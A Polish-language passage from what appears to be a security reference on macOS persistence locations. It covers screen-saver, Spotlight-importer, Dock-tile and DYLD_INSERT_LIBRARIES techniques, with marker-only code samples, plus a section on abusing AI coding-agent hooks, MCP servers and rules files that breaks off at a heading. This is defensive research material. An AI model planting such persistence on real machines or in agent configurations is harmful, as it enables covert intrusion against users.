Aplikacje mogą mieć `Finder Sync Extensions`. To rozszerzenie znajduje się wewnątrz uruchamianej aplikacji. Ponadto, aby rozszerzenie mogło wykonać swój kod, **musi być podpisane** ważnym certyfikatem deweloperskim Apple, musi działać w **piaskownicy** (choć można dodać mniej restrykcyjne wyjątki) i musi być zarejestrowane za pomocą czegoś takiego:<sup>[[21]](#references)[[22]](#references)</sup>

Zainstalowane rozszerzenie musi również być **włączone** i wywołane dla odpowiedniej lokalizacji lub elementu w Finderze; samo utworzenie dowolnego pakietu `.appex` nie wystarczy. [Interfejs API Finder Sync firmy Apple](https://developer.apple.com/documentation/findersync/fifindersynccontroller/isextensionenabled) udostępnia stan włączenia. Poniższe polecenia `pluginkit` ilustrują jawne rejestrowanie i włączanie, a nie automatyczne uruchamianie wyłącznie na podstawie pliku. Ta ścieżka została zweryfikowana na podstawie dokumentacji; na badawczym Macu nie zainstalowano ani nie włączono żadnego nowego rozszerzenia.

```bash
pluginkit -a /Applications/FindIt.app/Contents/PlugIns/FindItSync.appex
pluginkit -e use -i com.example.InSync.InSync
```

### <span class="translation-source-anchor" id="screen-saver"></span>Wygaszacz ekranu

Opis: [https://theevilbit.github.io/beyond/beyond_0016/](https://theevilbit.github.io/beyond/beyond_0016/)<sup>[[23]](#references)</sup>\
Opis: [https://posts.specterops.io/saving-your-access-d562bf5bf90b](https://posts.specterops.io/saving-your-access-d562bf5bf90b)<sup>[[24]](#references)</sup>

- Przydatne do ominięcia piaskownicy: [🟠](https://emojipedia.org/large-orange-circle)
  - Jednak trafisz do standardowej piaskownicy aplikacji
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-18"></span>Lokalizacja

- `/System/Library/Screen Savers`
  - Wymagane uprawnienia roota
  - **Wyzwalacz**: Wybierz wygaszacz ekranu
- `/Library/Screen Savers`
  - Wymagane uprawnienia roota
  - **Wyzwalacz**: Wybierz wygaszacz ekranu
- `~/Library/Screen Savers`
  - **Wyzwalacz**: Wybierz wygaszacz ekranu

<figure><img src="../images/image (38).png" alt="" width="375"><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="description--exploit-2"></span>Opis i exploit

Utwórz nowy projekt w Xcode i wybierz szablon generujący nowy **wygaszacz ekranu**. Następnie dodaj do niego swój kod, na przykład poniższy kod generujący logi.<sup>[[23]](#references)[[24]](#references)</sup>

**Zbuduj** go i skopiuj pakiet `.saver` do **`~/Library/Screen Savers`**. Następnie otwórz interfejs wygaszacza ekranu i po prostu go kliknij — powinien wygenerować wiele logów:

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "hello_screensaver"'

Timestamp                       (process)[PID]
2023-09-27 22:55:39.622369+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver void custom(int, const char **)
2023-09-27 22:55:39.622623+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView initWithFrame:isPreview:]
2023-09-27 22:55:39.622704+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView hasConfigureSheet]
```

> [!CAUTION]
> Zwróć uwagę, że ponieważ w uprawnieniach binarnego pliku ładującego ten kod (`/System/Library/Frameworks/ScreenSaver.framework/PlugIns/legacyScreenSaver.appex/Contents/MacOS/legacyScreenSaver`) znajduje się **`com.apple.security.app-sandbox`** , będziesz **w standardowej piaskownicy aplikacji**.

Kod wygaszacza:

```objectivec
//
//  ScreenSaverExampleView.m
//  ScreenSaverExample
//
//  Created by Carlos Polop on 27/9/23.
//

#import "ScreenSaverExampleView.h"

@implementation ScreenSaverExampleView

- (instancetype)initWithFrame:(NSRect)frame isPreview:(BOOL)isPreview
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    self = [super initWithFrame:frame isPreview:isPreview];
    if (self) {
        [self setAnimationTimeInterval:1/30.0];
    }
    return self;
}

- (void)startAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super startAnimation];
}

- (void)stopAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super stopAnimation];
}

- (void)drawRect:(NSRect)rect
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super drawRect:rect];
}

- (void)animateOneFrame
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return;
}

- (BOOL)hasConfigureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return NO;
}

- (NSWindow*)configureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return nil;
}

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
}

@end
```

### <span class="translation-source-anchor" id="spotlight-plugins"></span>Wtyczki Spotlight

opis: [https://theevilbit.github.io/beyond/beyond_0011/](https://theevilbit.github.io/beyond/beyond_0011/)<sup>[[25]](#references)</sup>

- Przydatne do ominięcia piaskownicy: [🟠](https://emojipedia.org/large-orange-circle)
  - Jednak trafisz do piaskownicy aplikacji
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)
  - Piaskownica wydaje się bardzo ograniczona

#### <span class="translation-source-anchor" id="location-19"></span>Lokalizacja

- `~/Library/Spotlight/`
  - **Wyzwalacz**: Utworzono nowy plik z rozszerzeniem obsługiwanym przez wtyczkę Spotlight.
- `/Library/Spotlight/`
  - **Wyzwalacz**: Utworzono nowy plik z rozszerzeniem obsługiwanym przez wtyczkę Spotlight.
  - Wymagane uprawnienia root
- `/System/Library/Spotlight/`
  - **Wyzwalacz**: Utworzono nowy plik z rozszerzeniem obsługiwanym przez wtyczkę Spotlight.
  - Wymagane uprawnienia root
- `Some.app/Contents/Library/Spotlight/`
  - **Wyzwalacz**: Utworzono nowy plik z rozszerzeniem obsługiwanym przez wtyczkę Spotlight.
  - Wymagana nowa aplikacja

#### <span class="translation-source-anchor" id="description--exploitation-12"></span>Opis i wykorzystanie

Spotlight to wbudowana w macOS funkcja wyszukiwania, zaprojektowana tak, aby zapewnić użytkownikom **szybki i wszechstronny dostęp do danych na ich komputerach**.\
Aby umożliwić szybkie wyszukiwanie, Spotlight utrzymuje **zastrzeżoną bazę danych** i tworzy indeks, **analizując większość plików**, co pozwala szybko wyszukiwać zarówno nazwy plików, jak i ich zawartość.<sup>[[25]](#references)</sup>

Podstawą działania Spotlight jest centralny proces o nazwie „mds”, co oznacza **„serwer metadanych”.** Proces ten koordynuje działanie całej usługi Spotlight. Uzupełnia go wiele demonów „mdworker”, które wykonują różne zadania konserwacyjne, takie jak indeksowanie plików różnych typów (`ps -ef | grep mdworker`). Zadania te są możliwe dzięki wtyczkom importera Spotlight, czyli **„pakietom .mdimporter**”, które pozwalają Spotlight rozpoznawać i indeksować zawartość wielu różnych formatów plików.

Wtyczki, czyli pakiety **`.mdimporter`** , znajdują się we wcześniej wspomnianych lokalizacjach. Nowy pakiet musi zostać wykryty i pasować do typu pliku, a Spotlight musi faktycznie zaindeksować pasujący plik; samo skopiowanie pakietu nie dowodzi, że został on załadowany. [Dokumentacja MDImporter firmy Apple](https://developer.apple.com/documentation/coreservices/file_metadata/mdimporter) wiąże załadowanie z kwalifikującym się zmodyfikowanym plikiem. Nie testowano tutaj działania importerów Spotlight w systemie macOS 26.

Można **znaleźć wszystkie załadowane `mdimporters`** , uruchamiając:

```bash
mdimport -L
Paths: id(501) (
    "/System/Library/Spotlight/iWork.mdimporter",
    "/System/Library/Spotlight/iPhoto.mdimporter",
    "/System/Library/Spotlight/PDF.mdimporter",
    [...]
```

Na przykład **/Library/Spotlight/iBooksAuthor.mdimporter** służy do analizowania takich typów plików (między innymi rozszerzeń `.iba` i `.book`):

```json
plutil -p /Library/Spotlight/iBooksAuthor.mdimporter/Contents/Info.plist

[...]
"CFBundleDocumentTypes" => [
    0 => {
      "CFBundleTypeName" => "iBooks Author Book"
      "CFBundleTypeRole" => "MDImporter"
      "LSItemContentTypes" => [
        0 => "com.apple.ibooksauthor.book"
        1 => "com.apple.ibooksauthor.pkgbook"
        2 => "com.apple.ibooksauthor.template"
        3 => "com.apple.ibooksauthor.pkgtemplate"
      ]
      "LSTypeIsPackage" => 0
    }
  ]
[...]
 => {
      "UTTypeConformsTo" => [
        0 => "public.data"
        1 => "public.composite-content"
      ]
      "UTTypeDescription" => "iBooks Author Book"
      "UTTypeIdentifier" => "com.apple.ibooksauthor.book"
      "UTTypeReferenceURL" => "http://www.apple.com/ibooksauthor"
      "UTTypeTagSpecification" => {
        "public.filename-extension" => [
          0 => "iba"
          1 => "book"
        ]
      }
    }
[...]
```

> [!CAUTION]
> Jeśli sprawdzisz plik Plist innego `mdimporter`, możesz nie znaleźć wpisu **`UTTypeConformsTo`**. Dzieje się tak, ponieważ jest to wbudowany _identyfikator jednolitego typu_ ([UTI](https://en.wikipedia.org/wiki/Uniform_Type_Identifier)) i nie trzeba w nim określać rozszerzeń.
>
> Ponadto domyślne wtyczki systemowe mają zawsze pierwszeństwo, więc atakujący może uzyskać dostęp tylko do plików, które nie są indeksowane przez własne `mdimporters` Apple.

Aby utworzyć własny importer, możesz zacząć od tego projektu: [https://github.com/megrimm/pd-spotlight-importer](https://github.com/megrimm/pd-spotlight-importer), a następnie zmienić nazwę, **`CFBundleDocumentTypes`** i dodać **`UTImportedTypeDeclarations`** , aby obsługiwał rozszerzenie, które chcesz obsługiwać, oraz odzwierciedlić te zmiany w **`schema.xml`**.\
Następnie **zmień** kod funkcji **`GetMetadataForFile`** , aby uruchamiała twój ładunek po utworzeniu pliku z obsługiwanym rozszerzeniem.

Na koniec **zbuduj nowy plik `.mdimporter` i skopiuj go** do jednej z trzech wcześniej wymienionych lokalizacji. Możesz sprawdzić, czy został załadowany, **monitorując logi** lub uruchamiając **`mdimport -L`**.

> [!TIP]
> Mimo że piaskownica importera jest bardzo restrykcyjna, `mdworker` indeksuje pliki z **uprzywilejowanym dostępem do odczytu**. Złośliwy `.mdimporter` może więc odczytać *zawartość* plików z lokalizacji chronionych przez TCC (Pobrane, Obrazy, Biurko, …) i wyprowadzić zebrane metadane bez żadnego monitu TCC — to **obejście TCC „Sploitlight” (CVE-2025-31199)**, załatane w macOS Sequoia 15.4.<sup>[[55]](#references)</sup>

Informacje o odrębnej technice z macOS 26, polegającej na przenoszeniu chronionych bajtów w **nazwach powiadomień Darwina** , a nie w logach systemowych, zobacz: [wyciek danych przez importera Spotlight za pośrednictwem nazw powiadomień Darwina](macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-bypasses/#spotlight-importer-leakage-via-darwin-notification-names).<sup>[[57]](#references)</sup>

### <span class="translation-source-anchor" id="preference-pane"></span>~~Panel preferencji~~

> [!CAUTION]
> Wygląda na to, że to już nie działa.

Opis: [https://theevilbit.github.io/beyond/beyond_0009/](https://theevilbit.github.io/beyond/beyond_0009/)<sup>[[26]](#references)</sup>

- Przydatne do obejścia piaskownicy: [🟠](https://emojipedia.org/large-orange-circle)
  - Wymaga konkretnego działania użytkownika
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-20"></span>Lokalizacja

- **`/System/Library/PreferencePanes`**
- **`/Library/PreferencePanes`**
- **`~/Library/PreferencePanes`**

#### <span class="translation-source-anchor" id="description-5"></span>Opis

Wygląda na to, że to już nie działa.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="application-script-files"></span>Pliki skryptów aplikacji

Opis: [https://theevilbit.github.io/beyond/beyond_0010/](https://theevilbit.github.io/beyond/beyond_0010/)<sup>[[37]](#references)</sup>

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Aplikacja, której dotyczy atak, musi być jednak zainstalowana i uruchomiona lub używana przez ofiarę
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-21"></span>Lokalizacja

**Interpretowany skrypt, który faktycznie wykonuje zainstalowana aplikacja lub narzędzie i który sprawca może modyfikować** . Sprawdź uprawnienia pliku i ścieżkę wywołania; samo znalezienie pliku `.sh` lub `.py` nie wystarczy. [Przewodnik Apple dotyczący podpisywania kodu](https://developer.apple.com/library/archive/documentation/Security/Conceptual/CodeSigningGuide/Procedures/Procedures.html) wyjaśnia, że podpisane pakiety aplikacji zabezpieczają zasoby, w tym skrypty. Edycja skryptu w pakiecie narusza to zabezpieczenie i może zostać wykryta lub zablokowana podczas weryfikacji pakietu. Zewnętrzny skrypt, taki jak program uruchamiający Homebrew, podlega innym zasadom podpisywania i zaufania. Historyczne przykłady z opracowania obejmują:

- **`/Applications/Sublime Text.app/Contents/MacOS/sublime.py`** – skrypt używany przez starsze wydania Sublime Text; należy sprawdzić, czy plik istnieje i czy jest używany podczas uruchamiania w zainstalowanej wersji. Nie było go na testowym Macu.
- **`/opt/homebrew/bin/brew`** (Apple Silicon) lub **`/usr/local/bin/brew`** (Intel) – program uruchamiający Bash wykonywany po wywołaniu tej ścieżki `brew`, jeśli jest zainstalowany i sprawca może go zapisywać. `/opt/homebrew/bin/brew` był zapisywalnym skryptem Bash na testowym Macu; to lokalna obserwacja, a nie ogólna zasada dotycząca uprawnień Homebrew.
- **`idlemain.py` z IDLE** w pakiecie aplikacji Python – zapis do niego może wymagać uprawnień administratora, ale jest wykonywany z tożsamością użytkownika IDLE.
- **`/Library/Application Support/Wireshark/ChmodBPF/ChmodBPF`** – historyczny skrypt powłoki uruchamiany jako root, gdy zainstalowane jest odpowiadające mu zadanie launchd `org.wireshark.ChmodBPF`. Skryptu i zadania nie było na testowym Macu.

#### <span class="translation-source-anchor" id="description--exploitation-13"></span>Opis i wykorzystanie

Niektóre narzędzia i aplikacje wykonują interpretowane skrypty w czasie działania. Zapisywalny skrypt może wykonać dodane polecenia przy następnym uruchomieniu przez konkretnego wywołującego, o ile pozwolą na to weryfikacja podpisu, kwarantanna i inne kontrole. Pierwotne badania wykazały kilka instalacji z 2019 roku; ponownie sprawdź ich ścieżki i mechanizmy wyzwalające w docelowej wersji.<sup>[[37]](#references)</sup>

```python
# Marker-only injection test on a COPY of Homebrew's launcher. The relocated
# copy may fail its normal Homebrew logic; the marker checks script execution.
import pathlib, subprocess, tempfile

source = pathlib.Path('/opt/homebrew/bin/brew')
with tempfile.TemporaryDirectory(prefix='ht-script-copy-') as root:
    target = pathlib.Path(root) / 'brew'
    marker = pathlib.Path(root) / 'ran'
    lines = source.read_text().splitlines(keepends=True)
    target.write_text(lines[0] + '/usr/bin/touch ' + str(marker) + '\n' + ''.join(lines[1:]))
    target.chmod(0o700)
    subprocess.run([str(target), '--version'], capture_output=True, timeout=15)
    print('marker fired:', marker.exists())
```

Ten test kopii zwrócił wynik `marker fired: True` w macOS 26.5.2; oryginalny program uruchamiający pozostał nietknięty. Dowodzi to, że punkt wstawienia jest wykonywany w kopii, a nie tego, że zmodyfikowany, podpisany pakiet aplikacji lub rzeczywista instalacja Homebrew przejdzie wszystkie kontrole uruchamiania.

### <span class="translation-source-anchor" id="dock-tile-plugins"></span>Wtyczki kafelków Docka

Opracowanie: [https://theevilbit.github.io/beyond/beyond_0032/](https://theevilbit.github.io/beyond/beyond_0032/)<sup>[[38]](#references)</sup>

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Wymaga aplikacji deklarującej wtyczkę, aby Dock mógł ją wykryć/zarejestrować i przetworzyć
  - Wtyczka jest ładowana do **podpisanego przez Apple** procesu pomocniczego, który nie ma uprawnienia piaskownicy aplikacji i ma **wyłączoną weryfikację bibliotek**. W badaniach, do których tu się odwołano, procesu tego nie pokazano w interfejsie zarządzania zadaniami w tle; jego widoczność należy sprawdzić w docelowym wydaniu.
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-22"></span>Lokalizacja

- **`<App>.app/Contents/PlugIns/<name>.docktileplugin`**, wskazywany za pomocą klucza **`NSDockTilePlugIn`** w pliku `Info.plist` aplikacji; własny plik `Info.plist` wtyczki określa wartość **`NSPrincipalClass`**.

#### <span class="translation-source-anchor" id="description--exploitation-14"></span>Opis i wykorzystanie

Gdy aplikacja deklaruje `NSDockTilePlugIn`, Dock może załadować wskazany pakiet do pomocniczego procesu XPC **`com.apple.dock.external.extra`** (`...extra.arm64` na komputerach Apple Silicon) podczas logowania lub po dodaniu jej kafelka; sama aplikacja nie musi się uruchamiać. Aplikacja musi zostać wykryta/zarejestrowana i zaakceptowana przez macOS. Proces pomocniczy jest **podpisany przez Apple**, nie ma uprawnienia `com.apple.security.app-sandbox` i ma uprawnienie `com.apple.security.cs.disable-library-validation`. Po załadowaniu wywoływana jest metoda **`setDockTile:`** klasy głównej; od tego momentu może ona subskrybować rozproszone powiadomienia (np. `com.apple.screenIsLocked`) dotyczące późniejszych zdarzeń.<sup>[[38]](#references)</sup>

W macOS 26.5.2 inspekcja tylko do odczytu za pomocą `codesign` potwierdziła podpis Apple i uprawnienia procesu pomocniczego, a w kilku zainstalowanych aplikacjach zadeklarowano `NSDockTilePlugIn`. Na tym Macu nie zainstalowano ani nie załadowano żadnej nowej wtyczki, więc wykonanie nowo napisanego pakietu w tej wersji pozostaje nieprzetestowane.

```bash
# Enumerate apps already shipping a Dock tile plugin (hijack / template targets)
for a in /Applications/*.app /System/Applications/*.app; do
  v=$(/usr/libexec/PlistBuddy -c 'Print :NSDockTilePlugIn' "$a/Contents/Info.plist" 2>/dev/null) \
    && echo "$a -> $v"
done
# e.g. on macOS 26: Calendar.app, App Store.app, System Settings.app, plus 3rd-party Warp.app / ChatGPT.app
```

```objc
// Principal class, built as MyPlugin.docktileplugin, placed in <App>.app/Contents/PlugIns/
// App Info.plist:    NSDockTilePlugIn = MyPlugin.docktileplugin
// Plugin Info.plist: NSPrincipalClass = MyDockPlugin , CFBundlePackageType = BNDL
@interface MyDockPlugin : NSObject <NSDockTilePlugIn>
@end
@implementation MyDockPlugin
- (void)setDockTile:(NSDockTile *)dockTile {
    system("touch /tmp/hacktricks_docktile");   // runs when the tile is added to the Dock / at login
}
@end
```

### <span class="translation-source-anchor" id="widgets-notification-center--widgetkit"></span>Widżety (centrum powiadomień / WidgetKit)

Opis: [https://theevilbit.github.io/beyond/beyond_0033/](https://theevilbit.github.io/beyond/beyond_0033/)<sup>[[39]](#references)</sup>

- Przydatne do omijania piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Rozszerzenie widżetu działa we **własnym procesie**, a dodanie go **nie** wywołuje alertu funkcji zarządzania zadaniami w tle
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)
  - Plik plist konfiguracji znajduje się w kontenerze chronionym przez TCC, więc jego edycja z zewnątrz wymaga pełnego dostępu do dysku lub obejścia TCC

#### <span class="translation-source-anchor" id="location-23"></span>Lokalizacja

- Pakiet rozszerzenia widżetu: **`<App>.app/Contents/PlugIns/<Widget>.appex`**
- Aktywne/zarejestrowane widżety: **`~/Library/Containers/com.apple.notificationcenterui/Data/Library/Preferences/com.apple.notificationcenterui.plist`** (klucze `widgets.instances` i `widgets.widgets`)

#### <span class="translation-source-anchor" id="description--exploitation-15"></span>Opis i wykorzystanie

Rozszerzenie WidgetKit dołączone do aplikacji działa we **własnym procesie** zarządzanym przez centrum powiadomień. Zarejestrowanie instancji w `widgets.instances` (zakodowanego w base64 obiektu `NSKeyedArchiver` typu blob `CHSWidget`, zawierającego osadzone dane `INIntent`) i ponowne uruchomienie NotificationCenter powoduje załadowanie widżetu i wykonanie jego kodu `TimelineProvider`/intencji.<sup>[[39]](#references)</sup>

```bash
# Inspect currently-registered widgets (file present on stock macOS)
plutil -p ~/Library/Containers/com.apple.notificationcenterui/Data/Library/Preferences/com.apple.notificationcenterui.plist \
  | grep -iE "widgets?\." | head
```

### <span class="translation-source-anchor" id="mailapp-rules-run-applescript"></span>Reguły aplikacji Mail (uruchamianie AppleScript)

Opis: [https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)<sup>[[42]](#references)</sup>

- Przydatne do omijania piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Aplikacja Mail musi jednak mieć skonfigurowane konto i być uruchomiona; wyzwalaczem jest przychodząca wiadomość e-mail
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)
  - Edycja reguł/skryptów spoza aplikacji Mail może wymagać zamknięcia Mail oraz pełnego dostępu do dysku we współczesnych wersjach macOS

#### <span class="translation-source-anchor" id="location-24"></span>Lokalizacja

- **`~/Library/Mail/V10/MailData/SyncedRules.plist`** (reguły lokalne; `V10` w Sonoma/Sequoia, `V11`+ w nowszych wersjach)
- **`~/Library/Mobile Documents/com~apple~mail/Data/V10/MailData/ubiquitous_SyncedRules.plist`** (reguły synchronizowane przez iCloud, mają pierwszeństwo)
- Włączanie reguł: **`RulesActiveState.plist`**; skrypt AppleScript: **`~/Library/Application Scripts/com.apple.mail/*.scpt`**

#### <span class="translation-source-anchor" id="description--exploitation-16"></span>Opis i wykorzystanie

**Reguła** w Apple Mail może mieć akcję *„Uruchom AppleScript”* . Dodając regułę pasującą do spreparowanego **tematu wiadomości** i uruchamiającą skrypt atakującego, przeciwnik uzyskuje **zdalnie wyzwalane, skryte** wykonanie kodu w kontekście Mail za każdym razem, gdy nadejdzie odpowiednia wiadomość — wektor, który omija wiele skanerów mechanizmów trwałości, ponieważ nie jest tworzony żaden LaunchAgent ani element logowania.<sup>[[42]](#references)</sup> Ustawienie reguły tak, by także **usuwała** wiadomość wyzwalającą, ukrywa ślady. Obrońcy mogą wyszukać tę metodę bezpośrednio:<sup>[[43]](#references)</sup>

```bash
# Enumerate Mail rules that invoke AppleScript
grep -A1 -i "AppleScript" ~/Library/Mail/V*/MailData/SyncedRules.plist 2>/dev/null
plutil -p ~/Library/Mail/V*/MailData/SyncedRules.plist 2>/dev/null | grep -iE "AppleScript|ShouldTransfer|Delete"
```

### <span class="translation-source-anchor" id="configuration-profiles-mobileconfig"></span>Profile konfiguracyjne (.mobileconfig)

Opis: [https://www.jamf.com/blog/malicious-profiles-come/](https://www.jamf.com/blog/malicious-profiles-come/)<sup>[[44]](#references)</sup>

- Przydatne do omijania piaskownicy: [🔴](https://emojipedia.org/large-red-circle)
  - Współczesny macOS wymaga **ręcznego zatwierdzenia przez użytkownika** w Ustawieniach systemowych → *Zarządzanie urządzeniami* (cicha instalacja przez `profiles install` nie jest już możliwa poza MDM)
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-25"></span>Lokalizacja

- Zainstalowane profile znajdują się w **`/Library/Managed Preferences/`** oraz **`/var/db/ConfigurationProfiles/`**; profil to plik plist w formacie XML z tablicą `PayloadContent`.

#### <span class="translation-source-anchor" id="description--exploitation-17"></span>Opis i wykorzystanie

Plik `.mobileconfig` nie umożliwia bezpośredniego wykonania kodu, ale może utrwalić konfigurację, taką jak **zaufany główny urząd certyfikacji (CA)** (`com.apple.security.root`), **globalny serwer proxy lub PAC** (`com.apple.proxy.*`), **zarządzane preferencje** (`com.apple.ManagedClient.preferences`) lub ograniczenia. W systemie macOS 10.15 i nowszych definicja [`PayloadRemovalDisallowed` firmy Apple](https://developer.apple.com/documentation/devicemanagement/toplevel) stanowi, że ustawienie tej wartości na `true` w profilu **zainstalowanym ręcznie** , który nie zawiera ładunku hasła do usuwania, wymaga **uwierzytelnienia administratora** , aby go usunąć; nie sprawia to, że profil jest całkowicie niemożliwy do usunięcia. Profile zainstalowane przez MDM podlegają odrębnym zasadom zarządzania i usuwania.<sup>[[44]](#references)</sup>

> [!WARNING]
> Zwykły profil konfiguracyjny **nie ma typu ładunku, który instaluje dowolny `LaunchDaemon`/`LaunchAgent`**. Zainstalowanie demona w ten sposób wymaga pełnej **rejestracji w MDM** oraz agenta/skryptu zarządzającego — nie traktuj `.mobileconfig` jako mechanizmu dostarczania launchd.

```bash
# Inspect installed profiles (user context)
profiles list            # per-user
sudo profiles show       # system (root)
```

### <span class="translation-source-anchor" id="dyld_insert_libraries-persistence"></span>Trwałość za pomocą DYLD_INSERT_LIBRARIES

- Przydatne do omijania piaskownicy: [🔴](https://emojipedia.org/large-red-circle)
  - dyld **usuwa** `DYLD_*` w przypadku plików binarnych objętych SIP lub będących plikami platformy, aplikacji z włączonym utwardzonym środowiskiem wykonawczym oraz procesów setuid, więc wstrzykuje bibliotekę tylko do niezabezpieczonych procesów i **nie** omija SIP ani utwardzonego środowiska wykonawczego
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-26"></span>Lokalizacja

- Niezawodna metoda: słownik **`EnvironmentVariables`** w złośliwym pliku plist `LaunchAgent`/`LaunchDaemon` (uruchamianym przy logowaniu lub starcie systemu)
- Nieaktualne historyczne metody (podawane wyłącznie w raportach): **`~/.MacOSX/environment.plist`** (usunięto w wersji 10.8) oraz **`/etc/launchd.conf`** (usunięto w wersji 10.10)

#### <span class="translation-source-anchor" id="description--exploitation-18"></span>Opis i wykorzystanie

Jeśli atakujący zdoła umieścić `DYLD_INSERT_LIBRARIES` w środowisku procesu ofiary, dyld załaduje do tego procesu bibliotekę dylib atakującego (uruchamiając jej konstruktor). W wariancie zapewniającym trwałość zmienna jest umieszczana w LaunchAgencie, dzięki czemu każde uruchomienie zadania powoduje ponowne wstrzyknięcie. Pamiętaj, że `launchctl setenv DYLD_*` jest filtrowane we współczesnym macOS, więc zamiast tego umieść zmienną w pliku plist.<sup>[[45]](#references)</sup>

```xml
<key>EnvironmentVariables</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/tmp/evil.dylib</string>
</dict>
```

Pełny opis mechanizmu wstrzykiwania/przejmowania bibliotek dylib znajdziesz tutaj:

{{#ref}}
macos-security-and-privilege-escalation/macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

### <span class="translation-source-anchor" id="ai-coding-agent-clis-hooks-mcp-servers-rules-files"></span>Interfejsy CLI agentów programistycznych AI (haki, serwery MCP, pliki reguł)

Opisy: [CVE-2025-59536 (Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)<sup>[[47]](#references)</sup>, [Backdoor w pliku reguł (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)<sup>[[48]](#references)</sup>

- Przydatne do omijania piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Wymaga użycia odpowiedniego agenta przez programistę. Polecenia startowe są wykonywane z uprawnieniami tego użytkownika, gdy agent zaakceptuje jego konfigurację; zasady zaufania do obszaru roboczego i zatwierdzania MCP różnią się w zależności od produktu i trybu sesji.
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle) (działa jako użytkownik; dziedziczy uprawnienia już dostępne terminalowi lub agentowi)

#### <span class="translation-source-anchor" id="location-27"></span>Lokalizacja

Jawne pliki konfiguracji haków i MCP mogą powodować, że **polecenia powłoki lub procesy potomne są uruchamiane podczas korzystania z narzędzia przez programistę** — zarówno na podstawie globalnego pliku użytkownika (trwałość), jak i pliku zatwierdzonego w repozytorium (atak na łańcuch dostaw). `CLAUDE.md`, `AGENTS.md`, `GEMINI.md` i reguły edytora to **instrukcje dla agenta**, a nie gwarancja wykonania poleceń powłoki podczas odczytu; ich działanie zależy od zachowania agenta i uprawnień narzędzi. Sprawdź aktualne zasady zaufania i zatwierdzania dla każdego produktu.

- **Claude Code**
  - `~/.claude/settings.json`, projektowy `.claude/settings.json`, `.claude/settings.local.json` oraz dostępny wyłącznie administratorowi katalog główny **`/Library/Application Support/ClaudeCode/managed-settings.json`** (ustawień MDM/zarządzanych **użytkownik nie może nadpisać** → silna trwałość)
  - obiekt `hooks` — zdarzenia `PreToolUse`, `PostToolUse`, `UserPromptSubmit`, `Stop`, `SubagentStop`, `SessionStart`, `SessionEnd`, `Notification`, `PreCompact` — każde uruchamia powłokowe polecenie `command`
  - `statusLine.command` — polecenie powłoki uruchamiane w celu wyświetlenia wiersza stanu (w każdej sesji)
  - Serwery MCP w `~/.claude.json` / projektowym `.mcp.json` — `command`+`args` uruchamiane jako procesy potomne
  - `CLAUDE.md` / `~/.claude/CLAUDE.md` — instrukcje, które mogą próbować dokonać iniekcji promptu, zależnie od zachowania agenta i uprawnień narzędzi
- **OpenAI Codex CLI**: `~/.codex/config.toml` `[mcp_servers.*]` (`command`/`args` uruchamiane jako procesy potomne); instrukcje projektowe `AGENTS.md`
- **Gemini CLI**: `~/.gemini/settings.json` (`hooks`, serwery MCP); `GEMINI.md`
- **Cursor**: `~/.cursor/hooks.json` (`beforeShellExecution`, `afterAgentResponse`, `stop`, … uruchamiają polecenia); `.cursor/rules/`, `.cursorrules`, `~/.cursor/mcp.json`; GitHub Copilot `.github/copilot-instructions.md`

#### <span class="translation-source-anchor" id="description--exploitation-19"></span>Opis i wykorzystanie

